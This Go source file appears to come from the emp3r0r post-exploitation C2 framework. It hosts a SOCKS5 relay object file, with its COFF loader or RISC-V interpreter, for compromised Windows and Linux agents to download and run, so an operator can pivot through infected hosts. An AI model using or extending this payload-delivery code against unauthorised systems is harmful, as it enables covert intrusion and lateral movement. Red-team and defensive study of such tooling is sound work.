package modules

import (
	"fmt"
	"path/filepath"
	"strings"

	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/ftp"
	c2context "github.com/jm33-m0/emp3r0r/core/internal/cc/context"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/lib/crypto"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// ModSocks5 is the relay BOF a C agent runs for one SOCKS5 CONNECT.
const ModSocks5 = "socks5"

// CanRunSocks5BOF reports whether target serves the pivot by running the socks5
// BOF. The Go agent has the relay built in; the C agent runs the BOF.
func CanRunSocks5BOF(target *def.Emp3r0rAgent) bool {
	if target == nil || !strings.EqualFold(target.AgentImpl, "c") {
		return false
	}
	return strings.EqualFold(target.GOOS, "linux") ||
		strings.EqualFold(target.GOOS, "windows")
}

// hostWindowsSocks5Relay hosts the Windows BOF under the stable name the C
// agent derives for its platform, plus the COFFLoader dependency that
// execute_bof() fetches on its own. The Windows and Linux objects cannot share
// a name across simultaneous pivots, but the agent protocol currently derives
// socks5.<arch>.gz without an OS component; keep the stable name the existing
// Windows C agent expects.
func hostWindowsSocks5Relay(ctx *c2context.C2Context, target *def.Emp3r0rAgent, arch string) error {
	if arch != "amd64" && arch != "386" {
		return fmt.Errorf("socks5: no Windows relay for architecture %s", arch)
	}
	if _, err := ensureModuleDependencyHosted(ctx, "coffloader"); err != nil {
		return fmt.Errorf("host the BOF loader: %w", err)
	}
	config, ok := def.GetModule(ModSocks5)
	if !ok || config == nil || config.Path == "" {
		return fmt.Errorf("module %s is not installed", ModSocks5)
	}
	file := "socks5_windows_" + arch + ".o"
	payloadPath := filepath.Join(config.Path, file)
	if !util.IsFileExist(payloadPath) {
		if _, err := build_make_all(config); err != nil {
			return fmt.Errorf("build the Windows relay: %w", err)
		}
	}
	if !util.IsFileExist(payloadPath) {
		return fmt.Errorf("the Windows relay %s was not produced by the build", file)
	}
	hostCfg := *config
	hostCfg.AgentConfig.Files = []string{file}
	hosted, err := hostModulePayload(&hostCfg, file, arch)
	if err != nil {
		return fmt.Errorf("host the Windows relay: %w", err)
	}
	checksum := crypto.SHA256SumFile(payloadPath)
	if checksum == "" {
		return fmt.Errorf("cannot hash %s", payloadPath)
	}
	if err := ftp.RegisterWWWDownload(filepath.Base(hosted), target.UUID, 0, checksum, false); err != nil {
		return fmt.Errorf("register the Windows relay: %w", err)
	}
	logging.Infof("%s: hosted the Windows relay and its loader for agent %s", ModSocks5, util.AgentRef(target.UUID))
	return nil
}

// HostSocks5Relay makes the relay BOF and its loader downloadable by target.
//
// The C2 SOCKS5 listener sends `!proxy_start` to every agent. A Go agent
// answers with its built-in relay; a C agent fetches this BOF by its stable
// hosted name (`socks5.<arch>.gz`) when that command arrives, and the agent's
// command handler runs it. The operator's `socks_start` calls this, so the
// operator experience is identical for both agent kinds and the C2 server needs
// no module machinery: it only serves the file.
func HostSocks5Relay(target *def.Emp3r0rAgent) error {
	if !CanRunSocks5BOF(target) {
		return nil
	}
	ctx := &c2context.C2Context{Target: target}
	arch := agentArch(ctx)
	if arch == "" {
		return fmt.Errorf("cannot determine agent arch (GOArch=%q Arch=%q)", target.GOArch, target.Arch)
	}
	if strings.EqualFold(target.GOOS, "windows") {
		return hostWindowsSocks5Relay(ctx, target, arch)
	}

	// x86-64 runs the native object through the BOF loader; every other arch
	// runs the RV32 guest through the interpreter.
	if arch == "amd64" {
		if _, err := ensureModuleDependencyHosted(ctx, "coffloader_linux"); err != nil {
			return fmt.Errorf("host the BOF loader: %w", err)
		}
		if _, err := ensureModuleDependencyHosted(ctx, ModSocks5); err != nil {
			return fmt.Errorf("host %s: %w", ModSocks5, err)
		}
		logging.Infof("%s: hosted the relay BOF and its loader for agent %s", ModSocks5, util.AgentRef(target.UUID))
		return nil
	}

	if _, err := ensureModuleDependencyHosted(ctx, "rvvm_linux"); err != nil {
		return fmt.Errorf("host the RV32 interpreter: %w", err)
	}
	config, ok := def.GetModule(ModSocks5)
	if !ok || config == nil || len(config.AgentConfig.Files) == 0 || config.Path == "" {
		return fmt.Errorf("module %s is not installed", ModSocks5)
	}
	rvFile := riscvPayloadPath(config.AgentConfig.Files[0])
	if !util.IsFileExist(filepath.Join(config.Path, rvFile)) {
		if err := buildRiscvPayload(config, nil); err != nil {
			return fmt.Errorf("build the RV32 relay: %w", err)
		}
	}
	hosted, err := hostModulePayload(config, rvFile, arch)
	if err != nil {
		return fmt.Errorf("host the RV32 relay: %w", err)
	}
	checksum := crypto.SHA256SumFile(filepath.Join(config.Path, rvFile))
	if checksum == "" {
		return fmt.Errorf("cannot hash %s", rvFile)
	}
	// The agent derives this name from the module and its own arch.
	if err := ftp.RegisterWWWDownload(filepath.Base(hosted), target.UUID, 0, checksum, false); err != nil {
		return fmt.Errorf("register the RV32 relay: %w", err)
	}
	logging.Infof("%s: hosted the RV32 relay and its interpreter for agent %s", ModSocks5, util.AgentRef(target.UUID))
	return nil
}
